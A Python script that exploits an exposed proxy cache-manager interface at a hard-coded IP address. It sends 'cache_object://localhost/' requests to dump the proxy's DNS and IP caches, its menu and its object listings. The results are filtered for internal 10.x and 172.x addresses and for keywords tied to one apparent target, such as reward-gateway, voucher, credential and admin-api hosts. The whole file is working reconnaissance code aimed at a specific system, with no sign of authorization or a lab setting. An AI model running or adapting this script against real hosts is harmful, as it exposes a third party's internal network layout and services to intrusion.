import socket, re

BUD = [3500]
def out(s):
    if BUD[0] <= 0:
        return
    s2 = s[:BUD[0]]
    print(s2, flush=True)
    BUD[0] -= len(s2) + 1

def raw(ip, port, payload, timeout=6, cap=80000):
    try:
        s = socket.create_connection((ip, port), 4)
        s.settimeout(timeout)
        s.sendall(payload)
        d = b''
        while len(d) < cap:
            try:
                c = s.recv(8192)
            except socket.timeout:
                break
            if not c:
                break
            d += c
        s.close()
        h, _, b = d.partition(b'\r\n\r\n')
        ls = h.split(b'\r\n')
        return (ls[0].decode('latin1', 'replace') if ls else ''), b
    except Exception as e:
        return 'ERR ' + repr(e)[:40], b''

def co(action):
    return raw('3.33.252.102', 80,
               ('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/7.88\r\nAccept: */*\r\nConnection: close\r\n\r\n' % action).encode())

def dechunk(b):
    t = b.decode('latin1', 'replace')
    outl = []; i = 0
    while i < len(t):
        j = t.find('\r\n', i)
        if j < 0:
            outl.append(t[i:]); break
        hx = t[i:j].strip()
        try:
            n = int(hx, 16)
        except Exception:
            outl.append(t[i:]); break
        if n == 0:
            break
        outl.append(t[j + 2: j + 2 + n]); i = j + 2 + n + 2
    return ''.join(outl)

STRONG = re.compile(r'(rewardgateway|rewardgate|retailmeta|admin-api|wellbeing|storedvalue|supplier|credential|voucher|ecode|rg-?core|api-gateway|bminus|movespring)', re.I)
INTIP = re.compile(r'\b(10\.\d+\.\d+\.\d+|172\.(1[6-9]|2\d|3[01])\.\d+\.\d+)\b')

st, b = co('fqdncache')
t = dechunk(b)
lines = [l.rstrip('\r') for l in t.split('\n')]
strong = [l for l in lines if STRONG.search(l)]
internal = [l for l in lines if INTIP.search(l) and l not in strong]
out('== FQDN len=%d lines=%d strong=%d internal=%d' % (len(t), len(lines), len(strong), len(internal)))
for l in strong[:28]:
    out('FQS ' + l.strip()[:140])
out('-- internal(ip) --')
for l in internal[:14]:
    out('FQI ' + l.strip()[:140])

st, b = co('ipcache')
t = dechunk(b)
lines = [l.rstrip('\r') for l in t.split('\n')]
strong = [l for l in lines if STRONG.search(l)]
out('== IPC len=%d lines=%d strong=%d' % (len(t), len(lines), len(strong)))
for l in strong[:22]:
    out('IPS ' + l.strip()[:140])

out('== MENU ==')
st, b = co('menu')
t = dechunk(b)
ml = [l.rstrip('\r') for l in t.split('\n') if any(k in l.lower() for k in ('config', 'log', 'peer', 'server', 'manager'))]
for l in ml[:12]:
    out('MN ' + l.strip()[:120])

out('== OBJ ==')
st, b = co('objects')
t = dechunk(b)
out('OBJ %s len=%d %s' % (st[:14], len(t), t.replace('\n', ' | ')[:300]))
out('END')
